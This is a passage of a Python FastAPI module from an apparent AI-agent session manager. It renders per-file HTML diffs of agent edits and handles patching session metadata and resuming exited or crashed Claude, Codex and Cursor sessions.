        HtmlFormatter(nowrap=True, cssclass="pyghi-code") if code_lexer else None
    )

    def hl(text: str) -> str:
        if code_formatter is None or not text:
            return _html_escape(text)
        return highlight(text, code_lexer, code_formatter).rstrip("\n")

    old_ln = new_ln = 0
    rows: list[str] = []
    for line in diff_text.split("\n"):
        if not line:
            continue
        m = _HUNK_HEADER_RE.match(line)
        if m:
            old_ln = int(m.group(1))
            new_ln = int(m.group(2))
            rows.append(
                f'<tr class="diff-hunk">'
                f'<td class="ln" colspan="2">…</td>'
                f'<td class="code">{_html_escape(line)}</td>'
                f'</tr>'
            )
            continue
        if line.startswith("--- ") or line.startswith("+++ "):
            # File headers — already surfaced in the card head; skip to
            # avoid visual noise inside the table.
            continue
        if line.startswith("+"):
            content = line[1:]
            rows.append(
                f'<tr class="diff-add">'
                f'<td class="ln ln-old"></td>'
                f'<td class="ln ln-new">{new_ln}</td>'
                f'<td class="code"><span class="marker">+</span>{hl(content)}</td>'
                f'</tr>'
            )
            new_ln += 1
        elif line.startswith("-"):
            content = line[1:]
            rows.append(
                f'<tr class="diff-del">'
                f'<td class="ln ln-old">{old_ln}</td>'
                f'<td class="ln ln-new"></td>'
                f'<td class="code"><span class="marker">-</span>{hl(content)}</td>'
                f'</tr>'
            )
            old_ln += 1
        elif line.startswith(" "):
            content = line[1:]
            rows.append(
                f'<tr class="diff-ctx">'
                f'<td class="ln ln-old">{old_ln}</td>'
                f'<td class="ln ln-new">{new_ln}</td>'
                f'<td class="code"><span class="marker"> </span>{hl(content)}</td>'
                f'</tr>'
            )
            old_ln += 1
            new_ln += 1

    return f'<table class="diff-table">{"".join(rows)}</table>'


def _render_single_edit_diff(edit, path: str, code_lexer) -> str:
    """Per-edit diff renderer (fallback path).

    Uses the same table renderer as the cumulative view so both views
    share visual language. Handles Codex move/delete metadata explicitly
    and the Write-with-no-baseline case by synthesising an all-added diff.
    """
    from difflib import unified_diff

    if edit.tool == "ApplyPatchDelete" and edit.old is None:
        return (
            '<div class="diff-noop">'
            "File deleted. Codex recorded the path but not the previous file contents."
            "</div>"
        )
    if edit.tool == "ApplyPatchMove":
        from csm.api.files import _html_escape

        source = _html_escape(edit.source_path or "unknown path")
        destination = _html_escape(path)
        return (
            '<div class="diff-noop">'
            f'File moved from <span class="mono">{source}</span> to '
            f'<span class="mono">{destination}</span>.'
            "</div>"
        )
    if edit.old is None:
        # Write: all lines added.
        new_str = edit.new
        fake = (
            f"--- a/{path}\t(before write)\n"
            f"+++ b/{path}\n"
            f"@@ -0,0 +1,{new_str.count(chr(10)) + 1} @@\n"
            + "\n".join(f"+{line}" for line in new_str.split("\n"))
        )
        return _render_diff_table(fake, code_lexer)

    diff_iter = unified_diff(
        edit.old.splitlines(keepends=True),
        edit.new.splitlines(keepends=True),
        fromfile=f"a/{path}",
        tofile=f"b/{path}",
        n=6,
    )
    diff_text = "".join(diff_iter)
    if not diff_text:
        return '<div class="diff-noop">Edit produced no textual change.</div>'
    return _render_diff_table(diff_text, code_lexer)


@router.get("/{sid}/changes")
async def list_session_changes(sid: str, request: Request) -> dict[str, Any]:
    """Files touched by the backing agent in this session, aggregated per-path.

    Response shape:
        {
          "sid": "<sid>",
          "files": [
            {"path": "/abs/path.py", "edit_count": 3,
             "tools": ["Edit","Write"], "first_ts": "...", "last_ts": "..."},
            ...
          ],
          "total_edits": 12
        }

    Ordered by `last_ts` descending so the most-recently-touched file
    sits at the top of the panel. Empty `files` is a valid response
    (session has no editing activity in its transcript).
    """
    from csm.modules.session_manager.changes import summarize_by_file

    row, edits = await _load_edits_for_session(request, sid)
    summaries = summarize_by_file(edits)
    return {
        "sid": row.id,
        "total_edits": len(edits),
        "files": [
            {
                "path": s.path,
                "edit_count": s.edit_count,
                "tools": sorted(s.tools),
                "first_ts": s.first_ts,
                "last_ts": s.last_ts,
                "additions": s.additions,
                "deletions": s.deletions,
                "change_kind": s.change_kind,
            }
            for s in summaries
        ],
    }


def _render_one_file_section(
    file_path: str,
    file_edits: list,
    anchor_id: str,
    n_context: int | None = 6,
) -> tuple[str, dict]:
    """Render one file's diff block (a section in the all-files page).

    Returns (html, meta). meta = {net_add, net_del, mode} for the sidebar.

    Mode is `whole-file` when reverse-apply succeeded and we could diff
    the full session-start snapshot against the current disk file
    (context = whole file so unchanged lines display in normal color
    between changed rows, matching VS Code inline diff). Falls back to
    per-edit cards when reconstruction is impossible.
    """
    from difflib import unified_diff

    from pygments.lexers import get_lexer_for_filename
    from pygments.util import ClassNotFound

    from csm.api.files import _html_escape

    try:
        with open(file_path, encoding="utf-8", errors="replace") as fh:
            disk_content = fh.read()
    except (OSError, ValueError):
        disk_content = None

    try:
        code_lexer = get_lexer_for_filename(file_path, stripnl=False)
    except ClassNotFound:
        code_lexer = None

    reconstructed_pre = _reverse_apply_edits(disk_content, file_edits)

    net_add = net_del = 0
    if reconstructed_pre is not None and disk_content is not None:
        pre_lines = reconstructed_pre.splitlines(keepends=True)
        cur_lines = disk_content.splitlines(keepends=True)
        # Context lines around each hunk. Default `n_context=6` gives
        # GitHub-style compact diffs so review can scan quickly without
        # scrolling through hundreds of unchanged lines. Pass `n_context
        # =None` (via `?full=1` on diff-view) to fall back to the old
        # whole-file behavior when the reviewer wants complete context.
        n = (max(len(pre_lines), len(cur_lines)) + 1
             if n_context is None else max(0, n_context))
        diff_iter = unified_diff(
            pre_lines, cur_lines,
            fromfile=f"a/{file_path}", tofile=f"b/{file_path}",
            n=n,
        )
        diff_text = "".join(diff_iter)
        if diff_text:
            # Cheap add/del count for the sidebar badge (walk raw lines).
            for line in diff_text.split("\n"):
                if line.startswith("+++") or line.startswith("---"):
                    continue
                if line.startswith("+"):
                    net_add += 1
                elif line.startswith("-"):
                    net_del += 1
            body_html = _render_diff_table(diff_text, code_lexer)
        else:
            body_html = '<div class="diff-noop">No net textual change after all edits.</div>'
        mode_label = "whole file" if n_context is None else f"±{n_context} context"
    else:
        # Per-edit fallback — Write records or reconstruction failure.
        card_bodies: list[str] = []
        for i, edit in enumerate(file_edits):
            hunk_html = _render_single_edit_diff(edit, file_path, code_lexer)
            tool_class = edit.tool.lower().replace("-sub", "")
            ts_html = _html_escape(edit.ts) if edit.ts else ""
            sub_label = f" · sub #{edit.sub_index + 1}" if edit.tool == "MultiEdit-sub" else ""
            card_bodies.append(
                f'<div class="edit-block" id="{anchor_id}-edit-{i + 1}">'
                f'  <div class="edit-block-head mono">'
                f'    <span class="edit-idx">#{i + 1} of {len(file_edits)}</span>'
                f'    <span class="edit-tool tool-{tool_class}">{_html_escape(edit.tool)}{sub_label}</span>'
                f'    <span class="edit-ts">{ts_html}</span>'
                f'  </div>'
                f'  <div class="edit-block-body">{hunk_html}</div>'
                f'</div>'
            )
            # rough count
            if edit.tool not in {"ApplyPatchDelete", "ApplyPatchMove"}:
                net_add += edit.new.count("\n") + 1
                if edit.old:
                    net_del += edit.old.count("\n") + 1
        body_html = "".join(card_bodies)
        mode_label = "per-edit"

    # File header: collapse toggle + path + meta + per-file actions.
    # `data-file-anchor` on the section powers scroll-spy in the diff-view.
    from urllib.parse import quote as urlquote
    file_path_enc = urlquote(file_path, safe="")
    file_html = (
        f'<section class="file-section" id="{anchor_id}" data-file-anchor="{anchor_id}">'
        f'  <div class="file-section-head">'
        f'    <button type="button" class="file-collapse-btn" '
        f'      title="Toggle this file (click header, or press c when focused)" '
        f'      aria-label="Collapse file section">'
        f'      <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" '
        f'stroke-linecap="round" stroke-linejoin="round">'
        f'<polyline points="6 9 12 15 18 9"/></svg>'
        f'    </button>'
        f'    <span class="file-path mono">{_html_escape(file_path)}</span>'
        f'    <span class="file-meta mono">'
        f'      <span class="file-mode">{mode_label}</span>'
        f'      <span class="file-add">+{net_add}</span>'
        f'      <span class="file-del">−{net_del}</span>'
        f'    </span>'
        f'    <span class="file-actions">'
        f'      <button type="button" class="file-action" '
        f'        data-copy-path="{_html_escape(file_path)}" title="Copy path">'
        f'        <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" '
        f'stroke-linecap="round" stroke-linejoin="round">'
        f'<rect x="9" y="9" width="13" height="13" rx="2"/>'
        f'<path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"/></svg>'
        f'      </button>'
        f'      <a class="file-action" '
        f'        href="/api/files/preview?path={file_path_enc}" '
        f'        target="_blank" rel="noopener" title="Open file in preview">'
        f'        <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" '
        f'stroke-linecap="round" stroke-linejoin="round">'
        f'<path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z"/><circle cx="12" cy="12" r="3"/></svg>'
        f'      </a>'
        f'    </span>'
        f'  </div>'
        f'  <div class="file-section-body">{body_html}</div>'
        f'</section>'
    )
    return file_html, {"net_add": net_add, "net_del": net_del, "mode": mode_label}


@router.get("/{sid}/changes/diff-view", response_class=None)
async def session_change_diff_view(
    sid: str, request: Request, path: str | None = None,
    full: bool = False,
):
    """All-in-one HTML diff view for a session's file changes.

    Two modes, chosen by the presence of the `path` query param:
      * `?path=X` — single-file view (backward compat, direct-link
        friendly). Sidebar has just that one file; main area has one
        section for it.
      * omitted — **all files** the session touched, stacked in one page
        with a left sidebar of file anchors. This is the primary
        entry-point the Changes button now targets — the previous
        popover-then-per-file-tab flow was duplicative (both surfaces
        were listing "what files changed").

    Rendering per file:
      * Whole-file cumulative diff when we can reconstruct the
        session-start snapshot (reverse-apply every edit to disk
        content). Diff `n` is the file length so context lines fill
        the space between change hunks — matches VS Code inline diff.
      * Per-edit fallback when reconstruction fails (Write / disk gone
        / a later edit rewrote a region unrecoverably).
      * Every code row runs through pygments per-language lexer, so
        Python / TS / Vue / YAML etc. get syntax colors on top of the
        row-level +/- tint.

    Response is a single-page HTML shell — sidebar + main pane, no JS
    needed to switch files (anchor scrolling). Bookmarkable per file
    via `#file-N` anchor.
    """
    from fastapi.responses import HTMLResponse

    from csm.api.files import (
        _dual_pygments_css,
        _html_escape,
        _shell,
        lookup_session_ctx,
    )
    from csm.modules.session_manager.changes import (
        filter_by_path,
        summarize_by_file,
    )

    _row, edits = await _load_edits_for_session(request, sid)
    # Build session_context for the "Back to session" bar. The diff-view
    # always knows its sid (URL-embedded), so this is unconditional —
    # unlike preview where session_id is optional. Missing row = fall
    # back to a synthetic {sid} context so the back button still works.
    sm = getattr(request.app.state, "sessionmaker", None)
    session_ctx: dict[str, Any] | None = None
    if sm is not None:
        row = await lookup_session_ctx(sm, sid)
        if row is not None:
            session_ctx = {**row, "mode": "diff"}
    if session_ctx is None:
        session_ctx = {"sid": sid, "title": None, "agent": None, "mode": "diff"}

    # Pygments per-language CSS (for the syntax spans embedded in each
    # code cell of the diff table). `pyghi-code` is the class our
    # per-line highlighter wraps spans in.
    diff_css = _dual_pygments_css("pyghi-code")

    if path is not None:
        matched = filter_by_path(edits, path)
        if not matched:
            body = (
                '<div class="diff-page single-mode">'
                '<div class="state-card state-info">'
                '<div class="state-title">No edits recorded</div>'
                '<div class="state-body">'
                "The agent didn't touch this file in this session, or its history "
                "was pruned before we could parse it."
                "</div></div></div>"
            )
            return HTMLResponse(_shell(path, Path(path).name or path, body, diff_css, "DIFF", session_context=session_ctx))
        file_groups = [(path, matched)]
        page_title = Path(path).name or path
    else:
        # All-files mode: group edits by file, ordered by last_ts desc so
        # most-recently-touched appears first in the sidebar.
        summaries = summarize_by_file(edits)
        if not summaries:
            body = (
                '<div class="diff-page">'
                '<div class="state-card state-info">'
                '<div class="state-title">No file edits in this session</div>'
                '<div class="state-body">'
                "The agent has no recorded file-edit operations "
                "in this session."
                "</div></div></div>"
            )
            return HTMLResponse(_shell("Session diff", "Session diff", body, diff_css, "DIFF", session_context=session_ctx))
        file_groups = [(s.path, filter_by_path(edits, s.path)) for s in summaries]
        page_title = f"{len(summaries)} files · {len(edits)} edits"

    # Render each file section + collect sidebar entries.
    # `n_context` = 6 by default (GitHub-compact); pass `?full=1` in the
    # URL to render whole-file context. This is the primary "less
    # scrolling" ergonomic — reviewers can flip once they've narrowed
    # down which file they care about.
    n_context = None if full else 6
    sidebar_items: list[str] = []
    sections: list[str] = []
    total_add = total_del = 0
    for i, (fp, file_edits) in enumerate(file_groups):
        anchor = f"file-{i + 1}"
        section_html, meta = _render_one_file_section(fp, file_edits, anchor, n_context=n_context)
        sections.append(section_html)
        total_add += meta["net_add"]
        total_del += meta["net_del"]
        from pathlib import Path as _P
        basename = _P(fp).name or fp
        dirname = str(_P(fp).parent) if fp else ""
        sidebar_items.append(
            f'<a href="#{anchor}" class="sidebar-item">'
            f'  <span class="side-name mono">{_html_escape(basename)}</span>'
            f'  <span class="side-dir mono">{_html_escape(dirname)}</span>'
            f'  <span class="side-counts mono">'
            f'    <span class="side-add">+{meta["net_add"]}</span>'
            f'    <span class="side-del">−{meta["net_del"]}</span>'
            f'  </span>'
            f'</a>'
        )

    # Context / full toggle link — flips the query param so users can
    # opt into whole-file context without leaving the page. Keyboard
    # helper strip also lives in the summary line so power users know j
    # / k / [ / ] exist without reading source.
    from urllib.parse import quote as urlquote
    toggle_href_base = f"/api/sessions/{urlquote(sid)}/changes/diff-view"
    if path is not None:
        toggle_href_base += f"?path={urlquote(path, safe='')}"
        toggle_full_href = toggle_href_base + ("" if full else "&full=1")
    else:
        toggle_full_href = toggle_href_base + ("" if full else "?full=1")
    toggle_label = "Compact context" if full else "Show full context"
    header_summary = (
        f'{len(file_groups)} file{"s" if len(file_groups) != 1 else ""} · '
        f'<span class="hdr-add">+{total_add}</span> '
        f'<span class="hdr-del">−{total_del}</span>'
        f'  <span class="hdr-hint">— <kbd>j</kbd>/<kbd>k</kbd> file · '
        f'<kbd>[</kbd>/<kbd>]</kbd> change · <kbd>c</kbd> collapse</span>'
        f'  <a class="hdr-toggle" href="{toggle_full_href}" '
        f'title="Toggle between compact hunks (±6 context) and whole-file context">'
        f'{toggle_label}</a>'
    )

    # Per-file collapse, sidebar scroll-spy, keyboard nav (j/k walk files ·
    # [/] walk +/- changes · c toggle current file). Plain vanilla: this page
    # must open from a bare URL with no SPA loaded, so there is no bundler.
    diff_js = f'\n{script_tag("diff.js")}\n'
    body = (
        '<div class="diff-page">'
        f'  <div class="diff-summary">{header_summary}</div>'
        '  <div class="diff-layout">'
        '    <aside class="diff-sidebar">'
        f'      <div class="sidebar-head">Changed files</div>'
        f'      <div class="sidebar-list">{"".join(sidebar_items)}</div>'
        '    </aside>'
        '    <main class="diff-main">'
        f'      {"".join(sections)}'
        '    </main>'
        '  </div>'
        f'{diff_js}'
        '</div>'
    )
    # Extra CSS for the diff page — extend the shell's base pygments
    # colors with card + header chrome so cards + tool tags render even
    # if the shell CSS drops something. Appends to (does not replace) the
    # pygments base above — diff.css overrides .gd/.gi/.gu/.gh with
    # display:block + tinted backgrounds, so changed lines read as highlighted
    # rows rather than colored text runs.
    # Leading "\n" is load-bearing: this appends to the pygments block above,
    # and without a separator the two would run together on one line.
    diff_css += "\n" + asset("diff.css")
    # Shell needs a "path" for the copy-path button / download URL; use the
    # single file's path when in single-mode, else a synthetic session ident
    # so the shell chrome still renders coherently.
    shell_path = path if path is not None else f"session-{sid[:8]}-changes"
    return HTMLResponse(_shell(shell_path, page_title, body, diff_css, "DIFF", session_context=session_ctx))


@router.get("/{sid}/changes/diff")
async def session_change_diff(
    sid: str, path: str, request: Request,
) -> dict[str, Any]:
    """All agent edits to `path` in this session, in chronological order.

    Response shape:
        {
          "sid": "<sid>",
          "path": "/abs/path.py",
          "edits": [
            {"index": 0, "ts": "...", "tool": "Edit",
             "old": "...", "new": "...", "tool_use_id": "toolu_..."},
            ...
          ]
        }

    The frontend renders each edit as a mini diff. ``old`` is null when
    the transcript has no baseline (Claude Write and Codex move/delete
    metadata records).

    404 if the session row is missing; 200 with empty `edits` if the
    session has no edits for that path (safer than 404, since a caller
    might poll and races with a claude turn that hasn't landed yet).
    """
    from csm.modules.session_manager.changes import filter_by_path

    row, edits = await _load_edits_for_session(request, sid)
    matched = filter_by_path(edits, path)
    return {
        "sid": row.id,
        "path": path,
        "edits": [
            {
                "index": i,
                "ts": r.ts,
                "tool": r.tool,
                "old": r.old,
                "new": r.new,
                "tool_use_id": r.tool_use_id,
                "sub_index": r.sub_index,
                "source_path": r.source_path,
            }
            for i, r in enumerate(matched)
        ],
    }


class BindBody(BaseModel):
    # Accept both names for one release. `external_session_id` is the
    # canonical multi-agent name; `claude_session_id` is the deprecated
    # claude-era alias.
    external_session_id: str | None = None
    claude_session_id: str | None = None


class PatchBody(BaseModel):
    title: str | None = None
    # local:a79c795d — move a session between SessionProjects (or back to
    # the auto cwd bucket by sending ""/null). Empty string = unset.
    session_project_id: str | None = None
    # local:45b259b4 — right-click menu additions.
    pinned: bool | None = None
    manual_unread: bool | None = None
    highlighted: bool | None = None
    archived: bool | None = None


@router.patch("/{sid}")
async def patch_session(sid: str, body: PatchBody, request: Request):
    """Update mutable fields on a session (currently: title)."""
    mgr = _mgr(request)
    row = await mgr.get_session(sid)
    if row is None:
        raise HTTPException(status_code=404, detail="session not found")
    from csm.models.session import Session
    sm = request.app.state.sessionmaker
    async with sm() as db:
        sess = await db.get(Session, sid)
        if sess is None:
            raise HTTPException(status_code=404)
        if body.title is not None:
            stripped = body.title.strip() or None
            sess.title = stripped
            # `local:7a422f9d` — a UI rename claims ownership of the
            # title so adapters (claude custom-title tail, codex
            # threads.title poll) stop overwriting it. Clearing to null
            # releases the claim so external sources can take over
            # again on the next tick.
            sess.title_manual = stripped is not None
        if body.session_project_id is not None:
            # Empty string is a client-friendly "unset" marker.
            sess.session_project_id = body.session_project_id.strip() or None
        if body.pinned is not None:
            sess.pinned = bool(body.pinned)
        if body.manual_unread is not None:
            sess.manual_unread = bool(body.manual_unread)
        if body.highlighted is not None:
            sess.highlighted = bool(body.highlighted)
        if body.archived is not None:
            from csm.utils.time import now_utc_naive
            sess.archived_at = now_utc_naive() if body.archived else None
        await db.commit()
        await db.refresh(sess)
    return _serialize(sess)


@router.get("/{sid}/output")
async def session_output(sid: str, request: Request) -> Response:
    """Latest replayable PTY tail for live or ended-session review."""
    mgr = _mgr(request)
    row = await mgr.get_session(sid)
    if row is None:
        raise HTTPException(status_code=404, detail="session not found")
    data, source = await mgr.output_snapshot(sid)
    return Response(
        content=data,
        media_type="application/octet-stream",
        headers={
            "X-CSM-Output-Source": source,
            "X-CSM-Output-Bytes": str(len(data)),
            "Cache-Control": "no-store",
        },
    )


@router.post("/{sid}/resume")
async def resume_session(
    sid: str, request: Request, response: Response, start_async: bool = False,
    terminal: bool = False,
):
    """Resume an ACP session immediately or wait for a legacy/synchronous load."""
    if terminal or not start_async:
        return await _resume_session_impl(sid, request, terminal=terminal)
    mgr = _mgr(request)
    old = await mgr.get_session(sid)
    if old is None:
        raise HTTPException(status_code=404, detail="session not found")
    binding = getattr(old, "runtime_binding", None)
    if binding is None or binding.control_kind != ControlKind.ACP.value:
        raise HTTPException(status_code=422, detail="start_async requires an ACP session")
    ready: asyncio.Future[str] = asyncio.get_running_loop().create_future()

    def announce_placeholder(new_sid: str) -> None:
        if not ready.done():
            ready.set_result(new_sid)

    task = asyncio.create_task(_resume_session_impl(
        sid, request, on_acp_placeholder=announce_placeholder,
    ))
    done, _ = await asyncio.wait({ready, task}, return_when=asyncio.FIRST_COMPLETED)
    if task in done:
        return task.result()
    new_sid = ready.result()
    row = await mgr.get_session(new_sid)
    assert row is not None

    def observe_resume(finished: asyncio.Task) -> None:
        try:
            finished.result()
        except asyncio.CancelledError:
            pass
        except Exception:
            log.exception("asynchronous ACP resume failed sid=%s", new_sid)

    task.add_done_callback(observe_resume)
    response.status_code = 202
    return _serialize(row)


async def _resume_session_impl(
    sid: str, request: Request,
    on_acp_placeholder=None,
    terminal: bool = False,
):
    """Reopen an exited/crashed interactive agent conversation.

    The adapter translates `external_session_id` to its native resume form
    (`claude --resume …` or `codex resume …`). Only allowed when the source
    row is interactive and no longer running.

    Post-conditions we now enforce:
    - **exactly one** CSM row keeps the shared `claude_session_id` — the old
      row is nulled so EventStream / notification_bus's
      `where(claude_session_id == …).scalar_one_or_none()` unambiguously
      resolves to the fresh row (P0 #2).
    - if the old row is ORPHANED and its pid is still alive, we SIGKILL it
      before spawning so the new and old PTYs don't both write to the same
      JSONL (P0 #3).
    - `create_session` failures (bad cwd, PtyProcess.spawn OSError) map to
      typed HTTP responses instead of a bare 500 (P1 #9 / #11).
    - concurrent double-clicks are serialised via a per-sid lock — the
      second caller sees the row already promoted to a fresh session and
      gets 409 instead of spawning a duplicate (P0 #4 backend guard).
    """
    mgr = _mgr(request)
    old = await mgr.get_session(sid)
    if old is None:
        raise HTTPException(status_code=404, detail="session not found")
    if old.type != SessionType.INTERACTIVE:
        raise HTTPException(status_code=400, detail="only interactive sessions can be resumed")
    # ORPHANED is deliberately EXCLUDED from the allow-list. Root cause of the
    # "sessions dying with exit_code=-9" cascade: an orphan pid can be either
    # (a) a CSM-forked claude whose master fd was lost across a backend restart
    # — genuinely useless — OR (b) the same claude the user is actively driving
    # from a real terminal (e.g. tmux) that happens to also be tailed by CSM.
    # CSM has no way to tell (a) from (b), and the pre-fix Resume path blindly
    # SIGKILLed the orphan pid before spawning a fresh PTY → we routinely
    # nuked the user's live conversation. The safe operation is manual: user
    # runs `kill <pid>` in their shell if they want to reclaim, then Resume
    # from the resulting CRASHED/EXITED row (pid=dead → no ambiguity).
    if old.status not in (SessionStatus.EXITED, SessionStatus.CRASHED):
        raise HTTPException(
            status_code=409,
            detail=(
                f"cannot resume a session in status={old.status.value}. "
                "For orphaned sessions: CSM no longer owns the process; "
                "kill it manually via `kill <pid>` in your shell (pid is "
                "visible in the session card), then resume the resulting row."
                if old.status == SessionStatus.ORPHANED
                else f"cannot resume a session in status={old.status.value}"
            ),
        )
    from csm.backends import build_default_registry
    from csm.backends.base import Capability
    registry = getattr(request.app.state, "adapter_registry", None)
    if registry is None:
        # Lightweight endpoint tests and embedded callers may omit lifespan
        # wiring. Use the same canonical built-in registry as production.
        registry = build_default_registry()
    try:
        adapter = registry.get(old.agent)
    except Exception:
        adapter = None
    old_binding = getattr(old, "runtime_binding", None)
    if terminal and (
        old_binding is None
        or old_binding.control_kind != ControlKind.ACP.value
    ):
        # "Convert this ACP conversation to a terminal" is only meaningful
        # when there IS an ACP conversation to convert. The old name list
        # rejected by agent; the row's own binding answers it exactly.
        raise HTTPException(status_code=422, detail="terminal conversion requires an ACP session")
    acp_resume = (
        old_binding is not None
        and old_binding.control_kind == ControlKind.ACP.value
        and SessionFeature.RESUME.value in (old_binding.feature_snapshot or [])
    )
    if (old_binding is not None and old_binding.control_kind == ControlKind.ACP.value
            and not acp_resume and not terminal):
        raise HTTPException(status_code=422, detail="ACP session does not support session/load")
    if (terminal or not acp_resume) and (adapter is None or Capability.RESUME_SESSION not in adapter.capabilities):
        raise HTTPException(
            status_code=422,
            detail=f"agent {old.agent!r} does not support session resume",
        )
    if old.superseded_by:
        raise HTTPException(
            status_code=409,
            detail=f"this session was already resumed into {old.superseded_by[:8]}… — resume that row instead",
        )
    if not Path(old.cwd).is_dir():
        raise HTTPException(
            status_code=410,  # gone — the working directory backing this history entry no longer exists
            detail=f"original cwd no longer exists: {old.cwd}",
        )
    # Adapter-specific artifact preflight. Fail before spawning instead of
    # producing a fast-crashing zombie row when the CLI already pruned its
    # conversation history.
    resume_external_id = old.external_session_id
    if (terminal or acp_resume) and not resume_external_id:
        raise HTTPException(status_code=422, detail="ACP session has no external session id")
    missing_native_id = f"{old.agent} session has no native session ID; automatic resume is unavailable"
    recovered_rollout: Path | None = None
    if old.agent == "claude":
        if not resume_external_id:
            raise HTTPException(
                status_code=422,
                detail=(
                    "session has no external_session_id — nothing to resume "
                    "(this row predates durable Claude session binding)"
                ),
            )
        if not _jsonl_present(old.cwd, resume_external_id):
            raise HTTPException(
                status_code=410,
                detail=(
                    "Claude has removed this session's JSONL history, so it "
                    "can no longer be resumed. Archive or permanently delete "
                    "the history row, or start a new session."
                ),
            )
    elif old.agent == "codex":
        from csm.modules.session_manager.changes import (
            codex_rollout_session_id,
            find_codex_rollout,
        )
        rollout = None
        if old.rollout_path:
            candidate = Path(old.rollout_path)
            try:
                rollout = candidate if candidate.is_file() else None
            except OSError:
                rollout = None
        if rollout is None:
            rollout = await asyncio.to_thread(
                find_codex_rollout,
                settings.codex_sessions_dir,
                external_session_id=resume_external_id,
                cwd=old.cwd,
                started_at=old.started_at,
            )
        if rollout is None:
            if not resume_external_id:
                raise HTTPException(status_code=422, detail=missing_native_id)
            raise HTTPException(
                status_code=410,
                detail=(
                    "Codex rollout history is no longer available, so this "
                    "session cannot be resumed."
                ),
            )
        recovered_rollout = rollout
        rollout_external_id = await asyncio.to_thread(
            codex_rollout_session_id, rollout,
        )
        if not rollout_external_id:
            raise HTTPException(
                status_code=410,
                detail="Codex rollout exists but has no recoverable session id.",
            )
        if resume_external_id and resume_external_id != rollout_external_id:
            log.warning(
                "repairing split Codex resume identity sid=%s external_id=%s "
                "-> %s from rollout_path=%s",
                sid, resume_external_id, rollout_external_id, rollout,
            )
        # The rollout is the transcript shown for this history row, and its
        # line-0 session_meta is the definitive identity.  Old notification
        # cwd fallback code could poison only the DB id; resuming that stale id
        # would open a different conversation while the UI still showed this
        # rollout's history.
        resume_external_id = rollout_external_id

        # Heal legacy/split rows before entering the double-click lock so its
        # re-fetch sees one durable ``(id, rollout_path)`` identity.
        if (
            old.external_session_id != resume_external_id
            or old.rollout_path != str(recovered_rollout)
        ):
            sm = request.app.state.sessionmaker
            async with sm() as db:
                legacy = await db.get(SessionModel, sid)
                if legacy is not None:
                    legacy.external_session_id = resume_external_id
                    legacy.rollout_path = str(recovered_rollout)
                    await db.commit()

    if not resume_external_id:
        raise HTTPException(status_code=422, detail=missing_native_id)

    lock = mgr._resume_locks.setdefault(sid, asyncio.Lock())
    try:
        async with lock:
            # Re-fetch inside the lock: another /resume that won the race would
            # have set `superseded_by`, in which case there's nothing left to
            # resume from this row (the fresh chain-tail is elsewhere).
            fresh_old = await mgr.get_session(sid)
            if fresh_old is None or not fresh_old.external_session_id or fresh_old.superseded_by:
                raise HTTPException(status_code=409, detail="session already resumed by a concurrent request")
            external_sid_to_resume = fresh_old.external_session_id
            old_binding = getattr(fresh_old, "runtime_binding", None)
            conversation_id = (
                old_binding.conversation_id if old_binding is not None else None
            )
            if old_binding is None or old_binding.control_kind == ControlKind.ACP.value:
                # Failed ACP loads keep their binding for audit. The manager
                # allocates the next free epoch instead of reusing old+1.
                runtime_epoch = None
            else:
                runtime_epoch = old_binding.runtime_epoch + 1
            runtime_profile = (
                old_binding.as_profile() if old_binding is not None else None
            )
            if terminal:
                from csm.runtime.legacy import legacy_profile_for_adapter
                runtime_profile = legacy_profile_for_adapter(adapter)

            # Old row is guaranteed EXITED or CRASHED at this point (see the
            # allow-list at line 361), so its pid is either None or dead. We
            # deliberately do NOT touch the pid here — the pre-fix path did an
            # `os.kill(fresh_old.pid, SIGKILL)` for the ORPHANED branch and
            # that footgun killed the user's live conversation whenever the
            # orphan pid was still driven from another terminal. See the
            # comment on the status guard for the full incident.
            try:
                new_row = await mgr.create_session(
                    cwd=fresh_old.cwd,
                    type=SessionType.INTERACTIVE,
                    title=fresh_old.title,
                    resume_from=external_sid_to_resume,
                    agent=fresh_old.agent,
                    # Resuming through a different gateway than the original
                    # would move the spend without saying so.
                    launcher=getattr(fresh_old, "launcher", None),
                    allow_background=bool(getattr(fresh_old, "allow_background", False)),
                    conversation_id=conversation_id,
                    runtime_epoch=runtime_epoch,
                    runtime_profile=runtime_profile,
                    on_acp_placeholder=on_acp_placeholder,
                )
            except ClaudeSessionIdConflict as e:
                raise HTTPException(
                    status_code=409,
                    detail=f"external_session_id {e.external_session_id} is already claimed by a live session; end it first",
                )
            except FileNotFoundError as e:
                raise HTTPException(status_code=410, detail=f"cwd or argv[0] not found: {e}")
            except PermissionError as e:
                raise HTTPException(status_code=403, detail=f"permission denied spawning session: {e}")
            except ValueError as e:
                raise HTTPException(status_code=422, detail=str(e)) from e
            except OSError as e:
                raise HTTPException(status_code=500, detail=f"spawn failed: {e}")
            except AcpRemoteError as e:
                if (
                    fresh_old.agent == "cursor-agent"
                    and e.code == -32602
                    and conversation_id is not None
                ):
                    page = await request.app.state.conversation_store.history_page(
                        conversation_id, limit=1
                    )
                    if not page.items:
                        raise HTTPException(
                            status_code=410,
                            detail=(
                                "Cursor rejected session/load for this empty session. "
                                "It may not have saved history; start a new session."
                            ),
                        ) from e
                code = 410 if "not found" in e.message.lower() else 422
                raise HTTPException(status_code=code, detail=str(e)) from e
            except (AcpProtocolError, AcpProcessExited) as e:
                raise HTTPException(status_code=502, detail=str(e)) from e
            except TimeoutError as e:
                raise HTTPException(status_code=504, detail="ACP resume timed out") from e

            # Success — mark the old row `superseded_by = new_row.id`. Keep
            # `claude_session_id` intact so we can still find the JSONL if
            # the user ever needs to resume that predecessor manually;
            # EventStream / notification lookups by claude_session_id filter
            # `superseded_by IS NULL` so ambiguity is resolved. `resumed-into`
            # tag stays for backward-compat / provenance.
            sm = request.app.state.sessionmaker
            async with sm() as db:
                o = await db.get(SessionModel, sid)
                if o is not None:
                    o.superseded_by = new_row.id
                    current_tags = list(o.tags or [])
                    current_tags.append(f"resumed-into:{new_row.id}")
                    o.tags = current_tags
                    await db.commit()

        return _serialize(new_row)
    finally:
        # WeakValueDictionary drops the lock after all current waiters leave.
        # Do not pop here: a second waiter may still hold this lock, and a
        # third resume must not be given a fresh, concurrent lock.
        del lock


@router.post("/{sid}/bind")
